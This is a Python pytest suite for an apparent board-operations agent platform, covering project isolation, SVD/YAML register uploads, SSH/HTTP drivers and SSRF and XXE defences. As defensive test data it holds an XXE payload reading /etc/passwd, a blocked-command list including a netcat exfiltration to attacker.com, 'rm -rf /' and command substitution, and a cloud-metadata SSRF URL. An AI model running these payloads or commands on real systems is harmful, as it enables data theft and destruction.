"""v7.0 Phase 3 产品化端到端测试：一等 Project 工作区多项目严格隔离、CMSIS-SVD/YAML 自定义寄存器字典（含防 XXE）、真实 SSH/HTTP/沙箱南向驱动 SPI 与 1,742 行旧 Orchestrator 彻底退役。"""

from __future__ import annotations

import subprocess
from pathlib import Path
from typing import Any

import pytest
from fastapi.testclient import TestClient

from boardops.api import main as api_main
from boardops.auth.service import AuthService
from boardops.config import Settings
from boardops.drivers.base import SessionLeasePool, validate_readonly_command
from boardops.drivers.http_driver import HTTPWebhookDriver
from boardops.drivers.registry import SouthboundDriverRegistry
from boardops.drivers.ssh_driver import SSHCommandDriver
from boardops.harness.hooks import HarnessHookRunner
from boardops.harness.loop import UniversalAgentLoop
from boardops.harness.registry import PluginRegistry
from boardops.harness.tool_hub import ToolHub
from boardops.llm.client import ToolCallChunk
from boardops.ops.trace_store import TraceAndMemoryStore
from boardops.plugins_builtin import register_all_builtin_plugin_adapters

PROJECT_ROOT = Path(__file__).resolve().parents[1]

SAMPLE_SVD_XML = """<?xml version="1.0" encoding="utf-8"?>
<device>
  <name>MYBOARD_ASIC</name>
  <size>32</size>
  <peripherals>
    <peripheral>
      <name>CLKCTRL</name>
      <baseAddress>0x0200</baseAddress>
      <registers>
        <register>
          <name>PLL_STAT</name>
          <description>Custom ASIC PLL Status Register</description>
          <addressOffset>0x00</addressOffset>
          <size>16</size>
          <access>read-only</access>
          <fields>
            <field>
              <name>MAIN_LOCK</name>
              <description>Main PLL lock status</description>
              <bitRange>[0:0]</bitRange>
              <enumeratedValues>
                <enumeratedValue><name>UNLOCKED_FAULT</name><value>0</value></enumeratedValue>
                <enumeratedValue><name>LOCKED</name><value>1</value></enumeratedValue>
              </enumeratedValues>
            </field>
            <field>
              <name>TEMP_ALARM</name>
              <description>Die temperature alarm flag</description>
              <bitOffset>4</bitOffset>
              <bitWidth>1</bitWidth>
              <enumeratedValues>
                <enumeratedValue><name>NORMAL</name><value>0</value></enumeratedValue>
                <enumeratedValue><name>OVERTEMP_ALARM</name><value>1</value></enumeratedValue>
              </enumeratedValues>
            </field>
          </fields>
        </register>
      </registers>
    </peripheral>
  </peripherals>
</device>
"""

SAMPLE_YAML_REG = """
device: LINUX_BMC_CPLD
datasheet_ref: BMC_CPLD_v2.pdf
registers:
  - schema_id: BMC_CPLD_PWR_STAT
    register_name: PWR_STAT
    address: "0x0040"
    bit_width: 8
    read_only: true
    fields:
      - name: PSU_OK
        msb: 0
        lsb: 0
        description: Primary PSU rail status
        value_map:
          0: FAULT
          1: OK
        abnormal_values: [0]
"""


def _setup_phase3_env(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> tuple[TraceAndMemoryStore, AuthService, Settings, TestClient]:
    store = TraceAndMemoryStore(tmp_path / "phase3.db")
    cfg = Settings(
        auth_mode="required",
        demo_mode=False,
        seed_default_users=True,
        jwt_secret="phase3-test-jwt-secret-minimum-32-chars!!",
        secret_encryption_key="phase3-test-enc-key-minimum-32-chars!!",
        mcp_approval_secret="phase3-test-mcp-secret-minimum-32-chars!",
        trace_db_path=tmp_path / "phase3.db",
        upload_staging_dir=tmp_path / "staging",
        workspace_sandbox_dir=tmp_path / "workspaces",
    )
    auth_svc = AuthService(store, cfg)
    monkeypatch.setattr(api_main, "get_trace_store", lambda: store)
    monkeypatch.setattr(api_main, "get_auth_service", lambda: auth_svc)
    monkeypatch.setattr(api_main, "get_settings", lambda: cfg)
    client = TestClient(api_main.app)
    return store, auth_svc, cfg, client


def test_two_projects_strict_isolation_repo_svd_yaml_tickets_and_loop(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """验证同时存在两个项目工作区（板卡项目 A + 运维项目 B），代码仓、SVD/YAML 寄存器字典、问题单与对话会话严格隔离不串台。"""
    store, auth_svc, cfg, client = _setup_phase3_env(tmp_path, monkeypatch)
    admin_res = auth_svc.login("admin", "BoardOps#Admin2026")
    assert admin_res is not None
    admin_principal, admin_tok = admin_res
    hdr = {"Authorization": f"Bearer {admin_tok}"}

    # 准备两个独立本地代码仓目录
    repo_a = tmp_path / "repo_a_rf"
    (repo_a / "drivers").mkdir(parents=True)
    (repo_a / "drivers" / "custom_init.c").write_text(
        "static const reg_t init_tbl[] = {\n"
        '    { 0x0200, 0x01, "WRITE_TO_RO_PLL_STAT" },\n'
        "};\n",
        encoding="utf-8",
    )
    repo_b = tmp_path / "repo_b_linux"
    (repo_b / "src").mkdir(parents=True)
    (repo_b / "src" / "bmc_init.c").write_text(
        "static const reg_t bmc_tbl[] = {\n"
        '    { 0x0200, 0x01, "SAFE_IN_PROJECT_B" },\n'
        "};\n",
        encoding="utf-8",
    )

    # 1) 创建项目 A（自研单板）和项目 B（Linux 运维）
    r_a = client.post(
        "/workspace/projects",
        json={
            "name": "Project A RF Board",
            "description": "自研射频时钟板卡项目",
            "repo_path": str(repo_a),
        },
        headers=hdr,
    )
    assert r_a.status_code == 200
    proj_a_id = r_a.json()["project_id"]

    r_b = client.post(
        "/workspace/projects",
        json={
            "name": "Project B Linux Ops",
            "description": "成都集群服务器运维项目",
            "repo_path": str(repo_b),
        },
        headers=hdr,
    )
    assert r_b.status_code == 200
    proj_b_id = r_b.json()["project_id"]

    # 2) 项目 A 上传标准 CMSIS-SVD XML；同时验证恶意 XXE DOCTYPE/ENTITY 被 400 拦截
    xxe_payload = b'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><device><name>&xxe;</name></device>'
    r_xxe = client.post(
        f"/workspace/projects/{proj_a_id}/registers/upload",
        files={"file": ("evil.svd", xxe_payload, "application/xml")},
        headers=hdr,
    )
    assert r_xxe.status_code == 400
    assert "XXE" in r_xxe.json()["detail"] or "DOCTYPE" in r_xxe.json()["detail"]

    r_svd = client.post(
        f"/workspace/projects/{proj_a_id}/registers/upload",
        files={"file": ("myboard.svd", SAMPLE_SVD_XML.encode(), "application/xml")},
        headers=hdr,
    )
    assert r_svd.status_code == 200
    assert r_svd.json()["imported_count"] == 1
    assert r_svd.json()["registers"][0]["schema_id"] == "MYBOARD_ASIC_CLKCTRL_PLL_STAT"
    assert r_svd.json()["registers"][0]["read_only"] is True

    # 项目 B 上传 YAML 寄存器字典
    r_yaml = client.post(
        f"/workspace/projects/{proj_b_id}/registers/upload",
        files={"file": ("bmc.yaml", SAMPLE_YAML_REG.encode(), "text/yaml")},
        headers=hdr,
    )
    assert r_yaml.status_code == 200
    assert r_yaml.json()["registers"][0]["schema_id"] == "BMC_CPLD_PWR_STAT"

    # 验证两个项目的寄存器列表严格隔离
    regs_a = [
        r["schema_id"]
        for r in client.get(f"/workspace/projects/{proj_a_id}/registers", headers=hdr).json()[
            "registers"
        ]
    ]
    regs_b = [
        r["schema_id"]
        for r in client.get(f"/workspace/projects/{proj_b_id}/registers", headers=hdr).json()[
            "registers"
        ]
    ]
    assert regs_a == ["MYBOARD_ASIC_CLKCTRL_PLL_STAT"]
    assert regs_b == ["BMC_CPLD_PWR_STAT"]

    # 3) 为项目 A 和 B 分别录入自定义问题单
    r_ta = client.post(
        f"/workspace/projects/{proj_a_id}/tickets",
        json={
            "ticket_id": "PRJ-A-001",
            "title": "自研板卡高温失锁",
            "symptom": "PLL_STAT 读出 0x0010 伴随温度告警",
            "target_module": "CLKCTRL",
            "severity": "high",
        },
        headers=hdr,
    )
    assert r_ta.status_code == 200

    # 4) 在唯一执行内核 UniversalAgentLoop 中分别以项目 A / 项目 B 身份调用工具，验证寄存器解码 + Bring-up 只读审校完全项目隔离
    reg = PluginRegistry(PROJECT_ROOT / "plugins")
    hooks = HarnessHookRunner(reg)
    hub = ToolHub()
    register_all_builtin_plugin_adapters(
        hub,
        rag_engine=None,
        diagnosis_agent=None,
        mcp_client=None,
        scenarios={},
        settings=cfg,
        hook_engine=hooks,
    )

    turn_a = {"n": 0}
    captured_tool_outs: list[dict[str, Any]] = []

    class _StubProjectLLM:
        def generate_agent_turn_stream(self, messages: list[dict[str, Any]], **kwargs: Any):
            del kwargs
            turn_a["n"] += 1
            if turn_a["n"] == 1:
                yield {
                    "type": "tool_call",
                    "call": ToolCallChunk(
                        call_id="c_svd_1",
                        name="boardops-diagnostics__parse_register_bits",
                        arguments={
                            "schema_id": "MYBOARD_ASIC_CLKCTRL_PLL_STAT",
                            "hex_value": "0x0010",
                        },
                    ),
                }
                yield {
                    "type": "tool_call",
                    "call": ToolCallChunk(
                        call_id="c_ro_1",
                        name="boardops-rd-assist__audit_register_init_table",
                        arguments={"file_path": "drivers/custom_init.c"},
                    ),
                }
                yield {"type": "usage", "input_tokens": 100, "output_tokens": 20, "model": "stub"}
                return
            for m in messages:
                if m.get("role") == "tool":
                    captured_tool_outs.append({"content": str(m.get("content") or "")})
            yield {"type": "token", "delta": "已完成项目 A 自定义 SVD 解码与 Bring-up 审校。"}
            yield {"type": "usage", "input_tokens": 120, "output_tokens": 25, "model": "stub"}

    loop = UniversalAgentLoop(
        registry=reg,
        tool_hub=hub,
        hook_engine=hooks,
        llm_gateway=_StubProjectLLM(),  # type: ignore[arg-type]
        store=store,
        settings=cfg,
    )
    events_a = list(
        loop.stream_chat(
            session_id="sess_proj_a",
            message="请解码 MYBOARD_ASIC_CLKCTRL_PLL_STAT=0x0010 并审校 drivers/custom_init.c",
            principal=admin_principal,
            enabled_plugins=["boardops-diagnostics", "boardops-rd-assist"],
            extra_payload={"project_id": proj_a_id},
        )
    )
    assert any(e.get("event") == "session" and e.get("project_id") == proj_a_id for e in events_a)
    combined_tool_text = "\n".join(x["content"] for x in captured_tool_outs)
    # SVD 解析出 MAIN_LOCK=0 (UNLOCKED_FAULT) 与 TEMP_ALARM=1 (OVERTEMP_ALARM)
    assert "UNLOCKED_FAULT" in combined_tool_text
    assert "OVERTEMP_ALARM" in combined_tool_text
    # SVD read-only 寄存器 0x0200 自动赋能 Bring-up C 驱动审校器命中 RO_REGISTER_WRITE
    assert "RO_REGISTER_WRITE" in combined_tool_text

    # 验证会话列表按 project_id 精确过滤，不混入项目 B
    sess_a_list = client.get(f"/chat/sessions?project_id={proj_a_id}", headers=hdr).json()
    sess_b_list = client.get(f"/chat/sessions?project_id={proj_b_id}", headers=hdr).json()
    assert [s["session_id"] for s in sess_a_list] == ["sess_proj_a"]
    assert sess_b_list == []

    # 同样验证项目 B 的 C 审校不会误报项目 A 的 0x0200 只读寄存器
    ctx_b = loop._load_project_context(proj_b_id, admin_principal)
    b_audit = hub.invoke(
        hub.get("boardops-rd-assist__audit_register_init_table"),  # type: ignore[arg-type]
        {"file_path": "src/bmc_init.c"},
        {"principal": admin_principal, **ctx_b},
    )
    assert b_audit["ok"] is True
    assert not any(f["rule_id"] == "RO_REGISTER_WRITE" for f in b_audit["findings"])
    store.close()


def test_southbound_ssh_http_and_sim_drivers_security_and_encryption(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """验证 SSHCommandDriver 白名单/防注入/临时私钥销毁/HITL 审批、HTTPWebhookDriver 防 SSRF 以及 AES-GCM 密文落库。"""
    store, auth_svc, cfg, client = _setup_phase3_env(tmp_path, monkeypatch)
    admin_res = auth_svc.login("admin", "BoardOps#Admin2026")
    assert admin_res is not None
    hdr = {"Authorization": f"Bearer {admin_res[1]}"}

    # 1) SSHCommandDriver 离线确定性测试（注入 runner，验证 argv 构造、临时 0600 私钥清理与注入拦截）
    seen_argvs: list[list[str]] = []
    seen_key_paths: list[Path] = []

    def _fake_ssh_runner(argv: list[str], timeout_sec: float) -> subprocess.CompletedProcess[str]:
        del timeout_sec
        seen_argvs.append(list(argv))
        if "-i" in argv:
            kp = Path(argv[argv.index("-i") + 1])
            assert kp.exists()
            seen_key_paths.append(kp)
        return subprocess.CompletedProcess(
            args=argv,
            returncode=0,
            stdout="Linux lab-board-01 6.6.12 aarch64\n",
            stderr="",
        )

    drv = SSHCommandDriver(
        host="10.20.30.40",
        port=2222,
        username="ops",
        private_key_pem="-----BEGIN OPENSSH PRIVATE KEY-----\nTESTKEYDATA\n-----END OPENSSH PRIVATE KEY-----",
        max_sessions=1,
        runner=_fake_ssh_runner,
    )
    hc = drv.health_check()
    assert hc.ok is True
    assert "lab-board-01" in hc.message
    assert seen_argvs[0][0] == "ssh"
    assert "BatchMode=yes" in seen_argvs[0]
    assert "-p" in seen_argvs[0] and "2222" in seen_argvs[0]
    assert seen_argvs[0][-1] == "uname -a"
    # 临时私钥文件必须在执行后立即被覆写销毁
    assert len(seen_key_paths) == 1
    assert not seen_key_paths[0].exists()

    # Shell 元字符与非白名单命令必须 100% 阻断
    for evil_cmd in (
        "uptime; cat /etc/shadow",
        "df -h | nc attacker.com 4444",
        "uname $(id)",
        "rm -rf /",
        "cat /etc/passwd",
        "cat ../secret",
    ):
        with pytest.raises(ValueError):
            validate_readonly_command(evil_cmd, drv.readonly_whitelist)

    # 并发会话短租约槽位池上限校验
    pool = SessionLeasePool(max_sessions=1, lease_ttl_sec=10.0)
    with pool.acquire("alice"), pytest.raises(RuntimeError, match="槽位已满"), pool.acquire("bob"):
        pass

    # SSH 写动作强制 HITL approver 且仅允许预审结构化动作模板
    with pytest.raises(PermissionError):
        drv.execute_approved_action("restart_service", {"service": "nginx"}, approver="")
    with pytest.raises(ValueError):
        drv.execute_approved_action("arbitrary_shell", {}, approver="admin")
    act_res = drv.execute_approved_action(
        "restart_service", {"service": "nginx"}, approver="admin", comment="approved"
    )
    assert act_res.ok is True
    assert seen_argvs[-1][-1] == "systemctl restart nginx"

    # 2) HTTPWebhookDriver 严格阻断云元数据与私有内网 SSRF 及非白名单路径
    http_drv = HTTPWebhookDriver(base_url="http://169.254.169.254", allow_private=False)
    with pytest.raises(ValueError, match="SSRF"):
        http_drv.run_readonly_cmd("/health")
    with pytest.raises(ValueError, match="白名单"):
        http_drv.run_readonly_cmd("/admin/drop-all")

    # 3) REST API 创建南向连接 -> 验证 AES-GCM 密文落库、响应永不回显明文/密文 + SimulatedLabDriver 实时探测
    r_proj = client.post(
        "/workspace/projects",
        json={"name": "Southbound QA Project"},
        headers=hdr,
    )
    pid = r_proj.json()["project_id"]

    r_ssh = client.post(
        "/workspace/projects/connections",
        json={
            "project_id": pid,
            "name": "Chengdu Lab Board SSH",
            "driver_type": "ssh",
            "host": "10.20.30.40",
            "port": 22,
            "username": "ops",
            "auth_kind": "private_key",
            "secret": "-----BEGIN OPENSSH PRIVATE KEY-----\nSECRET_KEY_BODY\n-----END OPENSSH PRIVATE KEY-----",
        },
        headers=hdr,
    )
    assert r_ssh.status_code == 200
    ssh_body = r_ssh.json()
    assert ssh_body["has_secret"] is True
    assert ssh_body["secret_masked"] == "PEM••••KEY"
    assert "SECRET_KEY_BODY" not in str(ssh_body)
    assert "secret_encrypted" not in ssh_body

    raw_row = store.get_southbound_connection(
        ssh_body["connection_id"], tenant_id="default", include_secret=True
    )
    assert raw_row is not None
    assert str(raw_row["secret_encrypted"]).startswith("aesgcm2$")

    # 可选沙箱驱动测试连通性
    r_sim = client.post(
        "/workspace/projects/connections",
        json={
            "project_id": pid,
            "name": "Optional Lab Sandbox",
            "driver_type": "simulated_lab",
            "host": "sim-lab",
            "port": 22,
            "username": "",
            "auth_kind": "none",
            "secret": "",
        },
        headers=hdr,
    )
    assert r_sim.status_code == 200
    sim_id = r_sim.json()["connection_id"]
    r_test = client.post(f"/workspace/projects/connections/{sim_id}/test", headers=hdr)
    assert r_test.status_code == 200
    assert r_test.json()["ok"] is True
    assert "simulated nodes" in r_test.json()["message"]

    # 注册表解密构造驱动后可直接执行只读命令
    sb_reg = SouthboundDriverRegistry(store, cfg)
    _rec, built_sim = sb_reg.build_driver(sim_id, tenant_id="default")
    sim_out = built_sim.run_readonly_cmd("DSP TOPO", owner="admin")
    assert sim_out.ok is True and "BBU-01" in sim_out.stdout
    store.close()


def test_orchestrator_permanently_retired_and_projects_spa_route() -> None:
    """验证 1,742 行历史 orchestrator.py 已彻底从代码库删除、API 层无双编排快路径分流且 /projects SPA 路由无冲突。"""
    assert not (PROJECT_ROOT / "src" / "boardops" / "harness" / "orchestrator.py").exists()
    assert not hasattr(api_main, "get_chat_orchestrator")
    assert not hasattr(api_main, "_should_use_hardware_fastpath")

    client = TestClient(api_main.app)
    r_spa = client.get("/projects")
    assert r_spa.status_code == 200
    assert "BoardOps-Agent" in r_spa.text
    assert "script-src 'self'" in r_spa.headers.get("content-security-policy", "")
